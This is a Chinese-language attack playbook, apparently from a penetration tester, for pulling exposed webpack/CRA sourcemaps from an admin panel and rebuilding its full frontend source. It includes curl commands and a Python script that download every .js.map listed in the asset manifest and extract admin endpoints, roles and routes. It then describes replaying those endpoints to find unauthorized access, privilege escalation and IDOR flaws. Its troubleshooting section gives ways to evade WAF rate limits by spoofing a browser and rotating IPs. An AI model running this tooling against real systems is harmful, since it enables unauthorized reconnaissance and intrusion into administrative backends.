# CRA/webpack sourcemap 未关闭 → 管理后台前端源码全量还原（接口 / 路由 / 权限模型）

## 1. 结论

管理后台 SPA 的构建产物把 `.js.map` 一并发布到公网且未鉴权。sourcemap（version=3）里同时带
`sources`（源文件路径树）与 `sourcesContent`（**原始源码逐行原文**），因此不需要任何凭据就能把整个
管理端前端还原成可读工程：接口封装、常量、路由表、菜单、权限包装器、各业务页面的具体请求与参数。

本次实测产出（同类目标可直接对标）：387 个非 node_modules 源文件、156 个 `/v2/` 管理端接口、
49 条后台路由、role 分级 `admin / subAdmin / user`。

## 2. 前置条件

- 目标是 create-react-app / webpack 构建的 SPA（`/static/js/main.<hash>.chunk.js` + `/asset-manifest.json`）。
- 构建时未关闭 sourcemap（CRA 默认生产关闭，但很多项目被手工打开），或网关/CDN 未屏蔽 `*.js.map`。
- 匿名可达，不需要账号、Cookie、Token。
- 执行机配了系统代理时必须绕过（`curl --noproxy '*'` / urllib 空 ProxyHandler），否则代理页会污染判定。

## 3. 步骤

### 3.1 取构建清单（拿全部 map 路径，避免写死 hash）

```bash
curl -sk --noproxy '*' -o manifest.json -w '%{http_code} %{size_download}\n' \
  https://<ADMIN_HOST>/asset-manifest.json
python3 -c "import json;m=json.load(open('manifest.json'));print(len(m['files']));print(m['entrypoints'])"
```

`files` 的 value 是带前导 `/` 的路径，`.js` 与 `.js.map` 成对出现。清单里通常有几十~几百个 chunk，
懒加载页面的 chunk 也都在里面 —— **必须按清单全遍历**，只抓首页引用会漏掉 views/* 的业务模块。

### 3.2 单发主判据

```bash
curl -sk --noproxy '*' -o main.js.map -w '%{http_code} %{size_download}\n' \
  https://<ADMIN_HOST>/static/js/main.<hash>.chunk.js.map
```

判据（三条同时看）：

1. HTTP 200，`content-type: application/json`；
2. body 是 JSON 且 `version == 3`；
3. `sourcesContent` 数组存在、长度与 `sources` 对齐、元素是原始 JS 文本（`import ...` / `'use strict'` / JSX）。

只要 `sourcesContent` 有值就是"源码级"泄露；只有 `sources` 没有 `sourcesContent` 时，仍能拿到完整文件路径树
（模块名即功能名，足以推断接口模块与页面归属）。

### 3.3 批量下载 + 去重源码

```bash
cat > dump_maps.py <<'PY'
import json, os, re, sys, urllib.request

BASE = "https://<ADMIN_HOST>"
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/124.0 Safari/537.36"}
op = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # 绕过系统代理

def get(path):
    req = urllib.request.Request(BASE + path, headers=UA)
    with op.open(req, timeout=60) as r:
        return r.read()

man = json.loads(get("/asset-manifest.json"))
maps = sorted({v for v in man["files"].values() if v.endswith(".js.map")})
print("manifest files:", len(man["files"]), "maps:", len(maps))

os.makedirs("mapsrc", exist_ok=True)
srcs = {}
for i, p in enumerate(maps, 1):
    try:
        b = get(p)
    except Exception as e:
        print("ERR", p, e); continue
    open("mapsrc/" + p.strip("/").replace("/", "_"), "wb").write(b)
    try:
        m = json.loads(b)
    except Exception:
        print("NOT-JSON", p, len(b), "(可能是 SPA fallback 返回了 index.html)"); continue
    if m.get("version") != 3:
        print("NOT-V3", p); continue
    content = m.get("sourcesContent") or []
    for j, s in enumerate(m.get("sources", [])):
        if "node_modules" in s or s.startswith("webpack/"):
            continue
        srcs[s] = content[j] if j < len(content) and content[j] else ""
    print(i, "/", len(maps), p, len(b), "sources:", len(m.get("sources", [])))

json.dump(srcs, open("srcs.json", "w"), ensure_ascii=False)
print("非 node_modules 源文件:", len(srcs), "有正文的:", sum(1 for v in srcs.values() if v))
for s in sorted(srcs)[:300]:
    print("  ", s)
PY
python3 dump_maps.py
```

### 3.4 从还原的源码里直接点名提资产

```bash
python3 - <<'PY'
import json, re
d = json.load(open("srcs.json"))
body = "\n".join(d.values())

# 接口路径
ep = sorted(set(re.findall(r'["\'`](/v2/[A-Za-z0-9_\-/{}$:.]*)', body)))
print("/v2 endpoints:", len(ep))
for e in ep: print("  ", e)

# 后端基址与请求封装（api.js / constants.js 里）
for m in sorted(set(re.findall(r'https?://[A-Za-z0-9.\-:/]+', body))):
    print("host:", m)

# 角色 / 权限键
print("roles:", sorted(set(re.findall(r'["\'](admin|subAdmin|user)["\']', body))))
print("perm keys:", sorted(set(re.findall(r'["\']([a-z][A-Za-z]*(?:Permission|Access|Role)[A-Za-z]*)["\']', body)))[:80])

# 后台路由（routes.js / views/*）
print("routes:", sorted(set(re.findall(r'["\'](/[a-z][A-Za-z0-9\-/]*)["\']', body)))[:120])
print("views:", sorted({s for s in d if "/views/" in s}))
PY
```

## 4. 产出怎么用（这是本条的真正价值）

- `libs/api.js` → 后端 baseUrl、请求封装、鉴权头怎么带（Bearer / cookie 名 / refresh 逻辑在 `libs/refreshToken.js`）；
- `/v2/*` 清单 → 逐条匿名/低权重放，找未授权与垂直越权，不再是黑盒猜路径；
- `routes.js` + `views/*` → 每个后台页面对应的具体接口 + 参数名，直接构造 IDOR / 注入 / 上传测试；
- `role(admin/subAdmin/user)` + 权限包装器 → 前端门控只是显示层，把"该角色的页面"对应的接口用低权会话重放，验证后端是否也校验；
- 常量文件 → 枚举值（状态机、币种、审批状态），用于构造合法 body 通过 schema 校验。

## 5. 判据汇总

| 现象 | 判定 |
|---|---|
| `.js.map` 200 + `version:3` + `sourcesContent` 有原文 | 源码级泄露成立 |
| `.js.map` 200 但正文是 HTML | SPA fallback，不是真 map，往下看 `.js` 尾部 `//# sourceMappingURL=` |
| `.js.map` 404，但 `.js` 尾部有 `//# sourceMappingURL=data:application/json;base64,` | inline map，base64 解出来一样能还原 |
| `asset-manifest.json` 200 且列出 `.map` | 构建管线明确发布了 map，几乎必然可读 |

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 404 且体积很小 | map 已关闭。看 `.js` 尾部是否有 sourceMappingURL；再试 `<chunk>.js.map?`、`/static/js/<chunk>.map` 等变体 |
| 200 + `text/html` + 体积≈首页 | SPA 通配路由把 404 兜成 index.html。校验响应首字节必须是 `{"version":3` |
| 抓 3~5 个后开始 403 | CDN/WAF 限速或脚本指纹。加浏览器 UA、单线程、间隔 1~2s、换出口 IP |
| 内网/本地代理下全超时或 502 | 系统代理。`--noproxy '*'` 或 urllib 空 ProxyHandler |
| map 更新了但内容还是旧的 | CDN 对 `.map` 返回 `cache-control: immutable`（长缓存），换 hash 或加查询串绕缓存 |
| 只拿到 93/239 个 map | 正常，懒加载 chunk 分散；按 manifest 全遍历，失败项重试即可 |

## 7. 阴性对照（避免误报）

同目录取一个不存在的 `static/js/__nope__.js.map`，应返回 404 或 SPA 的 HTML —— 用它证明真实 map 的 200/JSON
不是 SPA fallback 造成的假阳性；同时对比一个已确认受保护的接口（401/403），说明泄露面仅限于静态构建产物。